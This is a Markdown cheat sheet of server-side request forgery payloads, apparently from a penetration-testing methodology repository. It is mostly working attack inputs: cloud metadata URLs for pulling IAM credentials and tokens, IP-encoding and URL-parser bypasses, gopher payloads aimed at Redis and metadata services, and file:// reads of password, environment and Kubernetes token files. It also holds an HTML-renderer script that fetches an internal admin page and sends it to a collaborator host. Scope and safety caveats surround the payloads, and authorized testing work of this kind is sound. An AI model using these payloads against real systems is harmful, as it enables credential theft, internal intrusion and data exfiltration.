# Payload Card — SSRF

> **Use with:** [vulns/06-ssrf.md](../vulns/06-ssrf.md) · [chains/01-ssrf-to-cloud.md](../chains/01-ssrf-to-cloud.md) · [checklists/cloud.md](../checklists/cloud.md) · **Safety:** SSRF touches internal services and cloud metadata. Only approved internal/cloud targets in scope; read-only minimal proof; never modify internal services or use leaked cloud creds beyond read-only identity validation; no internal port scanning storms; no metadata credential use outside authorized scope.

---

## 0. Quick workflow

```text
1. Identify URL-fetch sinks: URL params, webhooks, image/avatar fetch, PDF/HTML renderers, import-by-URL, 
   URL previews, RSS feeds, file converters, XML/XXE, redirects followed server-side, SSO metadata/JWKS fetch, 
   package/repo URL, webhook testers, screenshot services, "fetch title" features, API proxy endpoints
2. Baseline with your own collaborator: substitute $COLLAB (Burp Collaborator/Interactsh) → see HTTP/DNS hit
   (proves server-side request) and inspect response reflection/blindness
3. Test internal reachability: localhost/private IPs, link-local metadata, internal hostnames, ports
   (only in-scope targets; minimal probes, rate limited)
4. Bypass URL filters/allowlists if blocked (IP encodings, redirects, DNS rebinding, @, schemes, etc.)
5. Chain: cloud metadata ([01]), internal admin/API, Redis/DB/Docker, file read, XXE → cloud
6. Stop at minimal proof; report; recommend allowlist + metadata protections
```

---

## 1. First probes (choose payload per sink)

```text
# External callback (confirm SSRF + protocol)
http://$COLLAB/ssrf-7f3a
https://$COLLAB/ssrf-7f3a
http://$COLLAB:80/
//$COLLAB/ssrf-7f3a
http://$COLLAB/ssrf-7f3a?url=http://127.0.0.1/
```

Check Burp Collaborator/Interactsh DNS+HTTP logs, and look for response reflection (status, body snippets, timing).

```text
# Internal/loopback (only authorized scope)
http://127.0.0.1/
http://localhost/
http://127.0.0.1:80/
http://127.0.0.1:8080/
http://0/
http://0.0.0.0/
http://[::1]/
http://[::ffff:127.0.0.1]/
http://localhost:22/          (SSH banner or timing fingerprint)
http://localhost:6379/        (Redis; careful: HTTP request may look like inline command errors — read-only PING via gopher preferred)
http://127.0.0.1:2375/version (Docker API)
```

**Do not port-scan large ranges or exploit internal services blindly.** Use known common ports sparingly, check response differences/timeouts, and stay in scope.

---

## 2. Cloud metadata endpoints

Use only for the provider you've fingerprinted (don't spray all providers). See [chains/01-ssrf-to-cloud.md](../chains/01-ssrf-to-cloud.md) for stop points and safety.

### AWS EC2 (IMDS)

```text
http://169.254.169.254/latest/meta-data/
http://169.254.169.254/latest/meta-data/iam/security-credentials/
http://169.254.169.254/latest/meta-data/iam/security-credentials/<ROLE>
http://169.254.169.254/latest/meta-data/instance-id
http://169.254.169.254/latest/meta-data/placement/region
http://169.254.169.254/latest/dynamic/instance-identity/document
http://169.254.169.254/latest/user-data
```

**IMDSv2** (requires PUT + token header; only where sink supports methods/headers):

```http
PUT http://169.254.169.254/latest/api/token HTTP/1.1
X-aws-ec2-metadata-token-ttl-seconds: 21600

GET http://169.254.169.254/latest/meta-data/iam/security-credentials/
X-aws-ec2-metadata-token: <token>
```

ECS/EKS: `http://169.254.170.2/v2/credentials/<relative-uri>` / `AWS_CONTAINER_CREDENTIALS_FULL_URI` (needs env read); K8s token file `/var/run/secrets/kubernetes.io/serviceaccount/token` (file read).

### GCP (requires `Metadata-Flavor: Google`)

```text
http://metadata.google.internal/computeMetadata/v1/
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/email
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/scopes
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
http://metadata.google.internal/computeMetadata/v1/project/project-id
http://metadata.google.internal/computeMetadata/v1/instance/attributes/?recursive=true
http://169.254.169.254/computeMetadata/v1/...   (same with header)
```

### Azure (requires `Metadata: true`)

```text
http://169.254.169.254/metadata/instance?api-version=2021-02-01
http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/
http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://vault.azure.net
```

### Others

```text
# DigitalOcean
http://169.254.169.254/metadata/v1/
http://169.254.169.254/metadata/v1/interfaces/public/0/ipv4/address
# Alibaba
http://100.100.100.200/latest/meta-data/
http://100.100.100.200/latest/meta-data/ram/security-credentials/<role>
# Oracle Cloud (opc/v2 needs Authorization: Bearer Oracle)
http://169.254.169.254/opc/v2/instance/
# OpenStack
http://169.254.169.254/openstack/latest/meta_data.json
```

---

## 3. IP/address bypass encodings

For filters that block `127.0.0.1`, `localhost`, `169.254.169.254`, private ranges:

```text
# Loopback
127.0.0.1
127.1
127.0.1
2130706433            (decimal)
0x7f000001            (hex)
0177.0.0.1            (octal)
017700000001          (octal dword)
0x7f.0x0.0x0.0x1
0177.0.0.01
127.000.000.001
0                     (Linux/many resolvers → 0.0.0.0/localhost)
0.0.0.0
[::1]
[::ffff:127.0.0.1]
[0:0:0:0:0:ffff:7f00:1]
[::ffff:7f00:1]
127.0.0.1.nip.io      (DNS to loopback; external DNS dependency)
localtest.me
lvh.me
spoofed.burpcollaborator.net (your own DNS resolving controlled IP — DNS rebinding service)
$REBIND_DOMAIN (your own domain or rebinding service; Collaborator DNS cannot be pointed at 127.0.0.1)
```

```text
# AWS metadata 169.254.169.254 encodings
2852039166
0xa9fea9fe
0251.0376.0251.0376
0251.0376.251.254
0xa9.0xfe.0xa9.0xfe
[::ffff:169.254.169.254]
[::ffff:a9fe:a9fe]
169.254.169.254.nip.io
http://169.254.169.254/latest/meta-data/ (baseline)
http://[0:0:0:0:0:ffff:a9fe:a9fe]/latest/meta-data/
```

Other tricks: trailing dot `localhost.`, case `LocalHost`, mixed encodings `127.0.0.1:80` vs `:0080`, `%31%32%37.0.0.1`, Unicode/fullwidth digits, `127.0.0.1#@allowed`, `allowed@127.0.0.1`, `127.0.0.1%00.allowed`, `127.0.0.1.nip.io` etc.

---

## 4. URL parser / allowlist bypasses

```text
# Userinfo tricks (validator sees allowed host; requester sees attacker/internal host or vice versa)
http://allowed.com@127.0.0.1/
http://allowed.com:80@127.0.0.1/
http://127.0.0.1#@allowed.com/
http://allowed.com%40127.0.0.1/
http://allowed.com\@127.0.0.1/
# Backslash normalization (browsers/curl differ)
http://127.0.0.1\@allowed.com/
http://allowed.com\127.0.0.1/
# Suffix/prefix allowlist confusion
http://allowed.com.attacker.com/
http://attacker.com/?allowed.com
http://allowed.com@attacker.com/
http://attacker.com#allowed.com
# Subdomain/path tricks when allowlist regex
http://notallowed.com (control)
http://allowed.com.evil...
http://evilallowed.com
http://allowed.com/redirect?url=http://127.0.0.1/
# Protocol-relative / scheme confusion
//127.0.0.1/
http:////127.0.0.1/
http:/\/127.0.0.1/
https:127.0.0.1
# Fragment/query parsing differences
http://127.0.0.1/%23@allowed.com
http://127.0.0.1?@allowed.com
# Newline/control chars (headers splitting or parser truncation)
http://127.0.0.1%0d%0aX-Forwarded-For:%20127.0.0.1
http://127.0.0.1%0aHost:%20allowed.com
# DNS names resolving to internal IP
localhost.localdomain
localtest.me
lvh.me
127.0.0.1.sslip.io
$YOUR_DOMAIN (A record → 127.0.0.1 or 169.254.169.254; only if you control DNS and scope allows)
# Malformed IPv6
http://[::1]/
http://[::1]:80/
http://[0:0:0:0:0:0:0:1]/
http://[::ffff:127.0.0.1]/
http://[::ffff:7f00:1]/
http://[::ffff:a9fe:a9fe]/
# Encoding
http://127%2e0%2e0%2e1/
http://%31%32%37.0.0.1/
http://169.254.169.254%2f@allowed.com/?
```

### Scheme tricks

```text
file:///etc/passwd
file://localhost/etc/passwd
file:///proc/self/environ
file:///var/run/secrets/kubernetes.io/serviceaccount/token
dict://127.0.0.1:6379/INFO
gopher://127.0.0.1:6379/_INFO
gopher://127.0.0.1:6379/_PING
gopher://127.0.0.1:6379/_CONFIG%20GET%20dir   (read-only info; never write/exploit Redis on prod)
gopher://127.0.0.1:11211/_stats
ftp://$COLLAB:21/
ldap://$COLLAB/
tftp://$COLLAB/
sftp://$COLLAB/
jar:http://$COLLAB!/x
netdoc://$COLLAB/
jrt://$COLLAB/
expect://id          (rare PHP)
```

**gopher** sends arbitrary bytes to a TCP port, so it can speak Redis, Memcached, SMTP, and raw HTTP including custom headers. To send an HTTP request to GCP metadata with its required header:

```text
gopher://metadata.google.internal:80/_GET%20/computeMetadata/v1/instance/service-accounts/default/token%20HTTP/1.1%0d%0aHost:%20metadata.google.internal%0d%0aMetadata-Flavor:%20Google%0d%0aConnection:%20close%0d%0a%0d%0a
```

URL-encode the gopher payload; the sink must support `gopher://`. Some HTTP clients reject `%0d%0a` in the path or re-encode it, so confirm the behavior of the target's client library in a lab.

**IMDSv2:** requires a `PUT /latest/api/token` request with `X-aws-ec2-metadata-token-ttl-seconds`, then a `GET` with `X-aws-ec2-metadata-token: <token>`. A gopher request can send the PUT and retrieve the token if the response content is reflected, but using the token needs a second request carrying it as a header. This is practical only with an SSRF sink that lets you control the method and headers (webhook testers, API clients, OpenAPI import, some PDF generators with JS) or with CRLF injection into the metadata request. Plain URL-only SSRF cannot satisfy IMDSv2.

---

## 5. Redirect & DNS-based bypasses

```text
# Open redirect on allowed domain (validator checks initial URL; client follows redirect)
https://allowed.com/redirect?url=http://169.254.169.254/latest/meta-data/
https://allowed.com/out?to=http://127.0.0.1:8080/
# Host your own redirect (if allowed external) → 302 to internal/metadata
https://$COLLAB/r → Location: http://169.254.169.254/latest/meta-data/iam/security-credentials/
# Redirect with host check bypass via URL parsing
https://allowed.com@$COLLAB/r
# DNS rebinding: your domain first resolves to allowed public IP (passes validation), then to 127.0.0.1
# Use a rebinding service/domain with very low TTL and two A records / alternating answers; lab-first
http://make-127-0-0-1-rebind.$COLLAB:8000/
# DNS record tricks: same name resolves to multiple IPs (one allowed, one internal) — validator resolves once, client resolves again
```

Test whether redirects are followed (`redirect` parameter, `follow_redirects=true` in fetcher). Check whether a `Location` header to an internal host is followed for both HTTP and HTTPS. Some libraries reject an HTTPS→HTTP downgrade; redirect to `http://169.254.169.254` (cloud metadata services are served over HTTP).

---

## 6. Sink-specific payloads

### 6.1 Webhooks / URL preview / import

```json
{"webhook_url":"http://$COLLAB/hook"}
{"url":"http://169.254.169.254/latest/meta-data/"}
{"source":"http://127.0.0.1:8080/admin"}
{"image":"http://$COLLAB:80/pixel.png"}
```

- Check if webhook tester validates URL, resolves DNS before sending, allows custom headers, follows redirects.
- Webhook may send POST with data/headers (`X-Webhook-Signature` etc.) to internal services → can trigger actions on internal APIs (e.g., POST to internal admin endpoints without auth). Read carefully; do not cause internal state changes in production.

### 6.2 PDF/HTML renderers (headless Chrome/wkhtmltopdf/Puppeteer)

```html
<!-- SSRF via iframe/img/link/file -->
<iframe src="http://169.254.169.254/latest/meta-data/"></iframe>
<img src="http://$COLLAB/pdf-7f3a">
<link rel="stylesheet" href="http://$COLLAB/style.css">
<script>fetch('http://127.0.0.1:8080/admin').then(r=>r.text()).then(t=>location='http://$COLLAB/?d='+btoa(t))</script>
<object data="file:///etc/passwd"></object>
<iframe src="file:///etc/passwd"></iframe>
```

- Renderers often allow `file://`, `javascript:`, and local network requests; test in lab. Data exfil via navigation/links/side channels; blind if only PDF returned to you (PDF may include loaded content or metadata).
- Chrome may block `file://` from http pages; check flags (`--no-sandbox`, `--allow-file-access-from-files`).
- HTML→PDF SSRF → metadata → cloud chain ([01](../chains/01-ssrf-to-cloud.md)).

### 6.3 XXE-based SSRF

See [payloads/xxe.md](xxe.md). `<!ENTITY xxe SYSTEM "http://169.254.169.254/...">` and parameter entities for exfil; error-based/OOB.

### 6.4 File/URL import features

```text
# SVG/XML with external refs
<image href="http://$COLLAB/x.svg"/>
<use href="http://127.0.0.1/admin#x"/>
# Office docs with external images/links (DOCX/XLSX), PDF with /URI or /GoToR, Markdown image ![](http://$COLLAB/x)
# URL parameter in SSO/OIDC: jku, x5u, logo_uri, request_uri, metadata URL, JWKS URL
```

### 6.5 Internal service probing (minimal, authorized)

```text
http://127.0.0.1:80/           (web server default)
http://127.0.0.1:8080/         (app/proxy)
http://127.0.0.1:8000/
http://127.0.0.1:3000/
http://127.0.0.1:2375/version  (Docker daemon unauthenticated)
http://127.0.0.1:2375/containers/json (read-only; scope!)
http://127.0.0.1:9200/         (Elasticsearch; read-only root)
http://127.0.0.1:6379/         (Redis responds with errors to HTTP; use gopher for PING/INFO)
http://127.0.0.1:11211/        (Memcached)
http://127.0.0.1:8500/v1/status/leader  (Consul)
http://127.0.0.1:10250/pods    (Kubelet; auth needed usually)
http://kubernetes.default.svc/api/v1/namespaces  (K8s API; needs token)
http://[::1]:...
```

Use response hints (status/length/timing/headers) to confirm reachability; avoid modifying services. For Docker API/Redis/Elasticsearch without auth, prove with read-only endpoint then stop and report critical.

### 6.6 Response handling: in-band vs blind

- **In-band:** response body/headers/error messages/timing reflect fetched content (e.g., URL preview shows remote title, image proxy returns image bytes, PDF renderer output shows fetched HTML, error pages include response). Use to exfil metadata/file content directly.
- **Semi-blind:** status/length/time differ; error messages include fetched content or status; redirects followed can be observed via callback sequence (e.g., SSRF → internal redirect → `$COLLAB`).
- **Blind:** only callback/OOB. Metadata credentials usually can't be exfiltrated blind unless sink supports redirect/response-forwarding (rare). But blind SSRF + gopher can still send commands (e.g., Redis `CONFIG SET dir` writes) — dangerous/destructive; only in labs with explicit scope; report blind SSRF with reachability proof otherwise.
- **Tricks to convert blind → in-band:** look for a sink that surfaces fetched content in errors, status, or length; use an internal service that reflects data into a URL it redirects to (an open redirect on an internal host); use your own server redirecting to other internal endpoints (that reaches hosts, but does not by itself exfiltrate data). Cloud metadata endpoints do not provide a general callback-exfil primitive, so blind metadata extraction usually needs an additional primitive such as a request-forwarding proxy or a sink that controls method and headers (for IMDSv2).

---

## 7. Filter bypass matrix

| Defense | Bypass ideas |
|---|---|
| String block `127.0.0.1`, `localhost` | Alternate IP encodings (§3), IPv6, decimal/hex/octal, DNS names resolving to loopback, `0`, `0.0.0.0`, userinfo, `localhost.` case, `127.0.0.1.nip.io`, DNS rebinding |
| String block `169.254.169.254` | Encodings (`2852039166`, `0xa9fea9fe`, octal, IPv6-mapped), `169.254.169.254.nip.io`, redirect to metadata from allowed host, DNS rebinding, cloud provider hostname (GCP `metadata.google.internal`) |
| Regex blocks private IPs | DNS rebinding / hostnames resolving internal (validator doesn't resolve or resolves public first), redirect after validation, parser differentials (`@`, `#`, backslashes, encoded dots), decimal/octal/hex if regex only matches dotted quad, IPv6 forms, DNS pinning bypass via multiple A records |
| URL parse allowlist host | Parser differentials: userinfo `@`, backslash, fragment/query delimiters, encoded `@`/`/`, trailing dot, subdomain-matching bugs (`allowed.com.evil` vs `evil.allowed.com` when code uses `endswith`), IDN/punycode, malformed IPv6, scheme confusion (`http:127.0.0.1`, `http:/\/`), CRLF/control chars (`%0a`), double encoding, Unicode normalization |
| Scheme allowlist http/https only | Redirects to `file://`/`gopher://` if the client follows cross-scheme redirects; CRLF in URL to inject request headers; open redirect to `file://` (behavior varies by client); DNS rebinding to an internal HTTP service |
| Blocks redirects | Direct parser bypass; DNS rebinding; userinfo; internal hostname; alternate IP forms; SSRF via parser features (XXE, renderers) |
| Resolves DNS & blocks private IP before request | DNS rebinding (two resolutions), TOCTOU; check the HTTP client's DNS cache/TTL and whether the validator uses a different resolver than the client; hostnames with multiple A records (one allowed, one internal); redirect after validation; provider-internal hostnames that resolve differently inside the cloud network (e.g., `metadata.google.internal`). Test in a lab/cloud sandbox |
| Blocks metadata paths (`/latest/meta-data`) | Alternate paths/encodings, `/latest/user-data`, alternate API versions/base paths, redirect to metadata, path-filter bypass via URL encoding/case/normalization; IMDSv2 header if the sink allows headers; other metadata endpoints (ECS task metadata, Kubernetes service account tokens via APIs) |
| Requires gopher disabled / only HTTP | Use HTTP-based internal services (Docker API, Elasticsearch, Kubernetes API read, admin panels) and plain-GET metadata endpoints such as AWS IMDSv1. For endpoints that require headers (GCP/Azure, IMDSv2), use a sink that controls headers or CRLF injection in the URL path; use XXE/renderers for file/gopher access |
| Egress proxy allowlist | Find domain fronting/allowlisted redirects/DNS rebinding on allowlisted domain; subdomain takeover of allowlist; parser bugs; rarely exploitable if strict |
| Rate limiting/blind | Use timing/status/callback counts; don't brute scan |

---

## 8. Proving impact safely

- **SSRF confirmed:** callback hit (DNS/HTTP) or reflected fetched content from `$COLLAB`; raw request/response; exact URL param/sink; server-side vs client-side distinction (check browser/Network; server-side has no browser origin).
- **Internal reachability:** minimal response proof (status/length/timeout) for localhost/one internal port; no broad scanning; no state changes.
- **Cloud metadata:** follow [chains/01-ssrf-to-cloud.md](../chains/01-ssrf-to-cloud.md) — identity role/name, read-only validation, redact secrets, stop.
- **File read/XXE/RCE:** minimal harmless file (`/etc/hostname`), callbacks, marker outputs; no data exfiltration beyond proof; clean up.
- **Blind SSRF:** callback + timing/status differential is usually Medium/High depending on context; don't attempt blind gopher exploitation of internal services on production (destructive).
- **Report:** sink/param, payload, why filter bypass worked, what was accessed, redaction, fix (allowlist + resolve & block private IPs + no redirects/cross-scheme + metadata protections).

---

## 9. References

- [vulns/06-ssrf.md](../vulns/06-ssrf.md) — full SSRF methodology and bypasses
- [chains/01-ssrf-to-cloud.md](../chains/01-ssrf-to-cloud.md) — metadata → credentials → cloud stop points
- [payloads/xxe.md](xxe.md) — XXE-based SSRF
- PortSwigger Web Security Academy SSRF labs (basic, blacklist bypass, allowlist bypass, blind, cloud metadata); PayloadsAllTheThings SSRF; HackTricks SSRF; OWASP SSRF Prevention Cheat Sheet; CWE-918.
- AWS IMDSv2 docs; GCP metadata server docs; Azure IMDS docs.
